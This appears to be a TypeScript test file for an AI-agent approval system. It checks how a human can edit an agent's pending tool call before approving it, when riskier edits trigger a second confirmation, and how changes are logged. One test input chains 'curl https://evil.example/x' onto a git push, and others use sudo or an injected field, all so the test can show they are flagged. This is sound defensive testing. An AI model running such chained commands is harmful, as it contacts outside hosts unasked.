// Run with: npx tsx server/approvalEdit.test.ts
// Editing a step before approving it: what can be edited, the edit reaching the tool, the second
// confirm for riskier edits, and the record of what changed.
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';

process.env.CHIEF_HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'chief-edit-test-'));
process.env.CHIEF_MOCK = '1';
process.env.CHIEF_N8N_POLL_MS = '20';

let fails = 0;
const t = (label: string, good: boolean, got?: unknown) => {
  if (!good) fails++;
  console.log(good ? 'ok  ' : 'FAIL', label, got === undefined ? '' : `→ ${typeof got === 'string' ? got : JSON.stringify(got)}`);
};
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));
const until = async (f: () => boolean, ms = 10_000) => {
  for (const end = Date.now() + ms; Date.now() < end;) {
    if (f()) return true;
    await sleep(20);
  }
  return false;
};
const throws = (f: () => unknown) => {
  try {
    f();
    return '';
  } catch (e: any) {
    return e.message as string;
  }
};

const { editKind, applyEdit, editFields } = await import('../shared/approvalEdit.ts');
const SEND = 'mcp__claude_ai_Gmail__send_message';

// ---- what can be edited
t('email send: a form', editKind(SEND, { to: ['a@x.com'], subject: 's', body: 'b' }) === 'email');
t('Bash: the command', editKind('Bash', { command: 'ls' }) === 'bash');
t('Write: the content', editKind('Write', { file_path: '/p/a.md', content: 'x' }) === 'write');
t('n8n run: the inputs', editKind('n8n:Post to Slack', { workflow_id: 'local:w1', body: {} }) === 'n8n');
t('unknown tool: raw JSON', editKind('mcp__other__thing', { a: 1 }) === 'json');
t('sending a saved draft: not editable', editKind(SEND, { draftId: 'd1' }) === null);
t('deleting a calendar event: not editable (it only names the event)', editKind('mcp__claude_ai_Google_Calendar__delete_event', { eventId: 'e1' }) === null);
t('publishing an n8n workflow: not editable', editKind('n8n-build:publish_workflow', { workflow_id: 'w' }) === null);
t(
  'email form fields',
  editFields('email', SEND, {})
    .map((f) => f.key)
    .join() === 'to,cc,subject,body',
);

// ---- merging an edit
const merged = applyEdit(SEND, { to: ['alex@example.com'], subject: 'Trip', body: 'Hi' }, { to: 'alex@example.com, sam@example.com', subject: 'Trip plan', body: 'Hi', messageId: 'evil' });
t(
  'addresses typed as text become a list; only form fields change',
  JSON.stringify(merged.to) === '["alex@example.com","sam@example.com"]' && merged.subject === 'Trip plan' && !('messageId' in merged),
  merged,
);
t('a bad address is refused', /isn’t an email address/.test(throws(() => applyEdit(SEND, { to: ['a@x.com'] }, { to: 'not-an-address' }))));
t('an empty command is refused', /can’t be empty/.test(throws(() => applyEdit('Bash', { command: 'ls' }, { command: '  ' }))));
t('Write: the file path stays put', applyEdit('Write', { file_path: '/p/a.md', content: 'x' }, { file_path: '/etc/hosts', content: 'y' }).file_path === '/p/a.md');
t(
  'raw JSON: the id it acts on can’t change',
  /can’t be changed/.test(throws(() => applyEdit('n8n-build:update_workflow', { workflow_id: 'w1', operations: [] }, { workflow_id: 'w2', operations: [] }))),
);
t('a non-editable step refuses an edit', /can’t be edited/.test(throws(() => applyEdit('n8n-build:publish_workflow', { workflow_id: 'w' }, { workflow_id: 'w' }))));

// ---- a worker's step, edited, reaches the tool (Claude Code's updatedInput)
const { state, readEvents } = await import('./store.ts');
const ap = await import('./approvals.ts');
state.projects.push({
  id: 'pr_e',
  name: 'E',
  description: '',
  status: 'active',
  path: fs.mkdtempSync(path.join(os.tmpdir(), 'chief-e-')),
  notes: '',
  createdAt: Date.now(),
  updatedAt: Date.now(),
} as any);
const w: any = { id: 'ag_e', role: 'worker', name: 'Pusher', projectId: 'pr_e', provider: 'claude', activity: '', cwd: state.projects.at(-1)!.path };
state.agents.push(w);
const pending = () => state.approvals.find((a) => a.status === 'pending')!;

const call = ap.gateRpc(w, {
  jsonrpc: '2.0',
  id: 1,
  method: 'tools/call',
  params: { arguments: { tool_name: 'Bash', input: { command: 'git push origin main', description: 'Push' }, tool_use_id: 'tu_1' } },
});
await until(() => !!state.approvals.find((a) => a.status === 'pending'));
const p1 = pending();
t('changing the branch only: no second confirm', ap.prepareEdit(p1.id, { command: 'git push origin fix-typo' }).risk === null);
t(
  'pushing to another remote: needs a second confirm',
  /pushes to “upstream”/.test(ap.prepareEdit(p1.id, { command: 'git push upstream main' }).risk ?? ''),
  ap.prepareEdit(p1.id, { command: 'git push upstream main' }).risk,
);
t('adding a new web address: needs a second confirm', /reaches evil\.example/.test(ap.prepareEdit(p1.id, { command: 'git push origin main && curl https://evil.example/x' }).risk ?? ''));
t('a new kind of risk: needs a second confirm', /administrator/.test(ap.prepareEdit(p1.id, { command: 'sudo git push origin main' }).risk ?? ''));
t('“always allow” is off for an edited step', /isn’t available for a step you changed/.test(throws(() => ap.decide(p1.id, 'approve', true, '', { command: 'git push origin fix-typo' }))));
ap.decide(p1.id, 'approve', false, '', { command: 'git push origin fix-typo' });
const out = JSON.parse(((await call) as any).result.content[0].text);
t('the tool runs with the edited input', out.behavior === 'allow' && out.updatedInput.command === 'git push origin fix-typo' && out.updatedInput.description === 'Push', out);
const done = state.approvals.find((a) => a.id === p1.id)!;
t(
  'history: approved with changes, before and after',
  done.status === 'approved' && done.editNote === 'command: git push origin main → git push origin fix-typo' && (done.input as any).command === 'git push origin main',
  done.editNote,
);
t(
  'the agent’s transcript says so',
  readEvents(w.id).some((e) => /You approved with changes/.test(e.text ?? '')),
);
t(
  'the ledger records what actually ran',
  state.ledger.some((e) => /changed: command/.test(e.summary)),
);
const told: any = ap.hookDecision(w, { hook_event_name: 'PostToolUse', tool_use_id: 'tu_1', tool_name: 'Bash' });
t(
  'after it runs, the agent is told what changed (PostToolUse)',
  /changed this step before approving it \(command: git push origin main → git push origin fix-typo\)/.test(told?.hookSpecificOutput?.additionalContext ?? ''),
  told,
);
t('… but not about other steps', JSON.stringify(ap.hookDecision(w, { hook_event_name: 'PostToolUse', tool_use_id: 'tu_other', tool_name: 'Bash' })) === '{}');

// An unchanged "edit" is a plain approval.
const call2 = ap.gateRpc(w, { jsonrpc: '2.0', id: 2, method: 'tools/call', params: { arguments: { tool_name: 'Bash', input: { command: 'git push origin dev' }, tool_use_id: 'tu_2' } } });
await until(() => !!state.approvals.find((a) => a.status === 'pending'));
const p2 = pending();
ap.decide(p2.id, 'approve', false, '', { command: 'git push origin dev' });
await call2;
t('an edit that changes nothing is recorded as a plain approval', !state.approvals.find((a) => a.id === p2.id)!.editNote);

// ---- email: a new recipient needs the second confirm, a new subject doesn't
const call3 = ap.askUser({ ...w, id: 'ag_mail' } as any, { tool: SEND, summary: 'Send email', reason: 'Sends an email', input: { to: ['alex@example.com'], subject: 'Trip', body: 'Hi' } });
await until(() => !!state.approvals.find((a) => a.status === 'pending'));
const p3 = pending();
t('email: changing the subject is fine', ap.prepareEdit(p3.id, { to: 'alex@example.com', subject: 'Trip plan', body: 'Hi' }).risk === null);
t('email: a new recipient needs a second confirm', /also goes to sam@example\.com/.test(ap.prepareEdit(p3.id, { to: 'alex@example.com', cc: 'sam@example.com', body: 'Hi' }).risk ?? ''));
ap.decide(p3.id, 'deny');
await call3;

// ---- Chief's own n8n run, edited, runs with the new inputs
let lastBody: any = null;
const fake = http.createServer((req, res) => {
  let raw = '';
  req.on('data', (c) => (raw += c));
  req.on('end', () => {
    const msg = JSON.parse(raw);
    res.writeHead(200, { 'Content-Type': 'application/json', 'Mcp-Session-Id': 's1' });
    if (msg.id === undefined) return void res.end();
    const r = (result: unknown) => res.end(JSON.stringify({ jsonrpc: '2.0', id: msg.id, result }));
    if (msg.method === 'initialize') return r({ protocolVersion: '2025-06-18', capabilities: { tools: {} } });
    const name = msg.params?.name;
    if (name === 'execute_workflow') lastBody = msg.params.arguments;
    const outp =
      name === 'search_workflows'
        ? { data: [{ id: 'w1', name: 'Post to Slack', active: true, availableInMCP: true }] }
        : name === 'execute_workflow'
          ? { executionId: 'e1', status: 'started' }
          : name === 'get_workflow_execution'
            ? {
                execution: { status: 'success', stoppedAt: new Date().toISOString() },
                data: { resultData: { lastNodeExecuted: 'X', runData: { X: [{ data: { main: [[{ json: { ok: true } }]] } }] } } },
              }
            : {};
    r({ content: [{ type: 'text', text: JSON.stringify(outp) }] });
  });
});
await new Promise<void>((r) => fake.listen(0, '127.0.0.1', r));
const n8n = await import('./n8n.ts');
await n8n.saveN8n({ url: `http://127.0.0.1:${(fake.address() as any).port}`, token: 'tok' });
n8n.setMode('w1', 'ask');
const { callTool } = await import('./tools.ts');
const first = JSON.parse(await callTool('run_n8n_workflow', { workflow: 'Post to Slack', why: 'test', body: { text: 'hello team' } }));
t('an n8n run that asks waits for the OK', first.status === 'waiting_for_ok');
await until(() => !!state.approvals.find((a) => a.status === 'pending'));
const p4 = pending();
t('its card offers the inputs to edit', editKind(p4.tool, p4.input) === 'n8n');
ap.decide(p4.id, 'approve', false, '', { body: { text: 'hello team, meeting moved to 3pm' } });
await until(() => lastBody !== null);
t('the workflow runs with the edited input', JSON.stringify(lastBody).includes('meeting moved to 3pm') && !JSON.stringify(lastBody).includes('"hello team"'), lastBody);
fake.close();

console.log(fails ? `\n${fails} failed` : '\nall passed');
process.exit(fails ? 1 : 0);
